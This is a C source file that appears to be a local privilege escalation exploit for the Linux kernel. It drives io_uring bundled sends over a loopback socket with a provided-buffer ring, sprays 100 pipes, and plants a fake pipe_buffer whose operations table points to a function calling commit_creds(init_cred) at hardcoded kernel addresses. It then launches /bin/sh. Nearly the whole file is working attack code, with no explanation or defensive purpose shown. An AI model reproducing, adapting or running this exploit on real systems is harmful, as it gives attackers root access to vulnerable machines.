
#define _GNU_SOURCE
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <sys/socket.h>
#include <netinet/in.h>
#include <liburing.h>
#include <sched.h>
#include <fcntl.h>

#define QUEUE_DEPTH 8

#define TAG_CONNECT 100
#define TAG_ACCEPT  1337
#define TAG_SEND    200

#define BGID 1
#define NR_BUFS 64

#define SEND_ROUNDS 3
#define MAX_NR_MESSAGES 40
#define MESSAGE_SIZE 64

#ifndef IORING_RECVSEND_BUNDLE
#define IORING_RECVSEND_BUNDLE (1U << 4)
#endif


#define addr_init_cred      0xffffffff82c0d6c0
#define addr_commit_creds   0xffffffff812cded0

void rootsh(void) {
    void (*commit_creds)(void *) = (void *)addr_commit_creds;
    commit_creds((void *)addr_init_cred);
}

/*
 * Layout matches kernel's struct pipe_buf_operations:
 *   int  (*confirm)(struct pipe_inode_info *, struct pipe_buffer *);
 *   void (*release)(struct pipe_inode_info *, struct pipe_buffer *);
 *   bool (*try_steal)(struct pipe_inode_info *, struct pipe_buffer *);
 *   bool (*get)(struct pipe_inode_info *, struct pipe_buffer *);
 *
 * release is at offset 8. Kernel will call ops->release(pipe, buf)
 * on pipe close/read -> hits rootsh().
 */
struct pipe_buf_operations_fake {
    void *confirm;
    void *release;
    void *try_steal;
    void *get;
};

static void win() {
  char *argv[] = { "/bin/sh", NULL };
  char *envp[] = { NULL };
  puts("[+] win!");
  execve("/bin/sh", argv, envp);
}

struct fake_pipe {
    uint64_t page;
    uint64_t fp;
    void  *ops;
    unsigned int flags;
    unsigned long private;
};

#define CHECK(x) do {              \
    if ((x) == -1) {               \
        perror(#x);                \
        exit(EXIT_FAILURE);        \
    }                              \
} while (0)

// ================================
// STATIC BUFFERS FOR THIRD ROUND
// ================================

__attribute__((section(".text"), used, aligned(64)))
static const struct pipe_buf_operations_fake fake_ops = {
    .confirm   = (void *)rootsh,
    .release   = (void *)rootsh,   // <-- called via ops->release
    .try_steal = NULL,
    .get       = NULL,
};

__attribute__((section(".text"), used, aligned(64)))
static const struct fake_pipe buf3 = {
    .page    = 0x00000000004026a7,
    .fp      = 0x00000000004026a7,
    .ops     = (void *)&fake_ops,  // <-- ops points to pipe_buf_operations
    .flags   = 0,
    .private = 0,
};

static const char buf1[] = "AAAAAAAAAA";
static const char buf2[] = "BBBBBBBBBB";

static void check_uring(int ret, const char *msg)
{
    if (ret < 0) {
        fprintf(stderr, "%s: %s\n",
                msg, strerror(-ret));
        exit(EXIT_FAILURE);
    }
}

void pin_cpu(int cpu)
{
    cpu_set_t cpuset;
    CPU_ZERO(&cpuset);
    CPU_SET(cpu, &cpuset);
    if (sched_setaffinity(0, sizeof(cpuset), &cpuset) < 0) {
        perror("sched_setaffinity");
        exit(EXIT_FAILURE);
    }
}


static void submit(struct io_uring *ring)
{
    int ret = io_uring_submit(ring);

    check_uring(ret, "io_uring_submit");

    if (ret != 1) {
        fprintf(stderr,
                "Expected 1 SQE, submitted %d\n",
                ret);
        exit(EXIT_FAILURE);
    }
}

static int wait_cqe(struct io_uring *ring,
                    uint64_t expected_tag,
                    unsigned int *out_flags)
{
    struct io_uring_cqe *cqe;

    int ret = io_uring_wait_cqe(ring, &cqe);
    check_uring(ret, "io_uring_wait_cqe");

    uint64_t tag = io_uring_cqe_get_data64(cqe);
    int result = cqe->res;
    unsigned int flags = cqe->flags;

    io_uring_cqe_seen(ring, cqe);

    if (tag != expected_tag) {
        fprintf(stderr,
                "Unexpected CQE tag=%lu expected=%lu\n",
                (unsigned long)tag,
                (unsigned long)expected_tag);
        exit(EXIT_FAILURE);
    }

    if (result < 0) {
        fprintf(stderr,
                "CQE failed: %s (%d)\n",
                strerror(-result), result);
        exit(EXIT_FAILURE);
    }

    if (out_flags)
        *out_flags = flags;

    return result;
}

static struct io_uring_sqe *get_sqe(struct io_uring *ring)
{
    struct io_uring_sqe *sqe = io_uring_get_sqe(ring);

    if (!sqe) {
        fprintf(stderr, "Cannot reserve SQE\n");
        exit(EXIT_FAILURE);
    }

    return sqe;
}

int main(void)
{
    pin_cpu(0);
    struct io_uring ring;
    struct io_uring_sqe *sqe;
    int ret;

    int pfds[100][2];

    setvbuf(stdout, NULL, _IONBF, 0);

    // ================================
    // CREATE SERVER SOCKET
    // ================================

    int sockfd = socket(AF_INET, SOCK_STREAM, 0);
    CHECK(sockfd);

    int opt = 1;

    CHECK(setsockopt(
        sockfd,
        SOL_SOCKET,
        SO_REUSEADDR,
        &opt,
        sizeof(opt)
    ));

    struct sockaddr_in addr = {
        .sin_family = AF_INET,
        .sin_port = htons(8080),
        .sin_addr.s_addr = htonl(INADDR_LOOPBACK)
    };

    CHECK(bind(
        sockfd,
        (struct sockaddr *)&addr,
        sizeof(addr)
    ));

    CHECK(listen(sockfd, 1));

    int client = socket(AF_INET, SOCK_STREAM, 0);
    CHECK(client);

    // ================================
    // INITIALIZE IO_URING
    // ================================

    ret = io_uring_queue_init(
        QUEUE_DEPTH,
        &ring,
        0
    );

    check_uring(ret, "queue_init");

    // ================================
    // CONNECT
    // ================================

    sqe = get_sqe(&ring);

    io_uring_prep_connect(
        sqe,
        client,
        (struct sockaddr *)&addr,
        sizeof(addr)
    );

    io_uring_sqe_set_data64(
        sqe,
        TAG_CONNECT
    );

    submit(&ring);
    wait_cqe(&ring, TAG_CONNECT, NULL);

    printf("[+] Connected\n");

    // ================================
    // ACCEPT
    // ================================

    struct sockaddr_in peer = {0};
    socklen_t addrlen = sizeof(peer);

    sqe = get_sqe(&ring);

    io_uring_prep_accept(
        sqe,
        sockfd,
        (struct sockaddr *)&peer,
        &addrlen,
        0
    );

    io_uring_sqe_set_data64(
        sqe,
        TAG_ACCEPT
    );

    submit(&ring);

    int server = wait_cqe(
        &ring,
        TAG_ACCEPT,
        NULL
    );

    printf("[+] Accepted connection\n");
    printf("[+] Server socket fd: %d\n", server);

    // ================================
    // REGISTER PROVIDED BUFFER RING
    // ================================

    int err = 0;

    struct io_uring_buf_ring *br =
        io_uring_setup_buf_ring(
            &ring,
            NR_BUFS,
            BGID,
            0,
            &err
        );

    if (!br) {
        fprintf(stderr,
                "Buffer ring setup: %s\n",
                strerror(-err));
        exit(EXIT_FAILURE);
    }

    printf("[+] Registered PBUF ring BGID=%d\n", BGID);

    int mask = io_uring_buf_ring_mask(NR_BUFS);

    // ================================
    // MESSAGE COUNTS
    // ================================

    const int nr_messages[SEND_ROUNDS] = {
        3,  // SEND #1
        3,  // SEND #2
        3   // SEND #3
    };

    // ================================
    // MESSAGE POINTERS
    // ================================

    const void *messages[SEND_ROUNDS][MAX_NR_MESSAGES];

    const void *bufs[SEND_ROUNDS] = {buf1, buf2, &buf3};

    // Per-round buffer lengths.
    // buf1 / buf2 are ASCII (strlen == sizeof-1), buf3 is a binary struct.
    const size_t buf_lens[SEND_ROUNDS] = {
        sizeof(buf1) - 1,             // "AAAAAAAAAA"
        sizeof(buf2) - 1,             // "BBBBBBBBBB"
        sizeof(struct fake_pipe),     // 40 bytes (contains NULs)
    };

    for (int round = 0; round < SEND_ROUNDS; round++) {
        for (int i = 0; i < MAX_NR_MESSAGES; i++) {
            messages[round][i] = bufs[round];
        }
    }

    // Storage for generated messages
    // used by SEND #1 and SEND #2.

    char generated[2][MAX_NR_MESSAGES][MESSAGE_SIZE] = {0};

    // ================================
    // INITIALIZE 40 BUFFERS PER ROUND
    // ================================

    size_t total_sent = 0;
    void *tmp = malloc(0x1000);

    // ================================
    // SEND THREE TIMES
    // ================================

    for (int round = 0; round < SEND_ROUNDS; round++) {

        int count = nr_messages[round];

        printf("\n");
        printf("================================\n");
        printf("       SEND ROUND %d\n", round + 1);
        printf("================================\n");

        size_t total_len = 0;
        if(round == 2){
            printf("allocating pipes\n");
            usleep(500000);
            for(int i = 0; i < 100; i++){
                CHECK(pipe(pfds[i]));
                int size = fcntl(pfds[i][0], F_SETPIPE_SZ, 0x1000);
                CHECK(size);
                printf("[+] Pipe %d capacity: %d bytes\n", i, size);            
            }
            printf("pipe spray done\n");
            usleep(500000);
        }

        // ================================
        // ADD 40 PROVIDED BUFFERS
        // ================================

        for (int i = 0; i < count; i++) {

            size_t len = buf_lens[round];

            io_uring_buf_ring_add(
                br,
                (void *)messages[round][i],
                len,
                i,
                mask,
                i
            );

            total_len += len;

            if (round == 2) {
                printf(
                    "[+] BID=%02d len=%zu (fake_pipe) addr=%p\n",
                    i,
                    len,
                    messages[round][i]
                );
            } else {
                printf(
                    "[+] BID=%02d len=%zu data=%s addr=%p\n",
                    i,
                    len,
                    (const char *)messages[round][i],
                    messages[round][i]
                );
            }
        }

        io_uring_buf_ring_advance(br, count);

        printf("[+] Number of buffers=%d\n", count);
        printf("[+] PBUF tail=%u\n", br->tail);
        printf("[+] Total length=%zu\n", total_len);

        // ================================
        // BUNDLED SEND
        // ================================

        sqe = get_sqe(&ring);

        io_uring_prep_send(
            sqe,
            client,
            NULL,
            0,
            0
        );

        sqe->flags |= IOSQE_BUFFER_SELECT;
        sqe->buf_group = BGID;
        sqe->ioprio |= IORING_RECVSEND_BUNDLE;

        io_uring_sqe_set_data64(
            sqe,
            TAG_SEND
        );

        printf(
            "[DEBUG] Press ENTER for SEND %d...\n",
            round + 1
        );

        usleep(500000);

        submit(&ring);

        // ================================
        // WAIT FOR COMPLETION
        // ================================

        size_t sent_total = 0;
        unsigned int flags = 0;

        do {
            int result = wait_cqe(
                &ring,
                TAG_SEND,
                &flags
            );

            printf(
                "[+] SEND CQE: res=%d flags=0x%x\n",
                result,
                flags
            );

            if (flags & IORING_CQE_F_BUFFER) {

                unsigned int bid =
                    flags >> IORING_CQE_BUFFER_SHIFT;

                printf(
                    "[+] First selected BID=%u\n",
                    bid
                );
            }

            sent_total += result;

        } while (flags & IORING_CQE_F_MORE);
        // ================================
        // ADD 40 PROVIDED BUFFERS
        // ================================
        printf(
            "[+] SEND %d completed: %zu bytes\n",
            round + 1,
            sent_total
        );

        if (sent_total != total_len) {
            fprintf(
                stderr,
                "Short SEND (%zu/%zu). Stopping.\n",
                sent_total,
                total_len
            );

            exit(EXIT_FAILURE);
        }

        total_sent += sent_total;

        printf(
            "[+] Round %d finished\n",
            round + 1
        );
    }

    printf("\n[+] Total sent: %zu bytes\n", total_sent);

    // ================================
    // CLEANUP
    // ================================

    for (int i = 0; i < 100; i++) {
        printf("closing pipe %d\n",i);
        close(pfds[i][0]);
        close(pfds[i][1]);
    }

     win();


    ret = io_uring_free_buf_ring(
        &ring,
        br,
        NR_BUFS,
        BGID
    );

    check_uring(ret, "free buffer ring");

    close(server);
    close(client);
    close(sockfd);

    io_uring_queue_exit(&ring);

    printf("\n[+] All operations completed\n");

    return 0;
}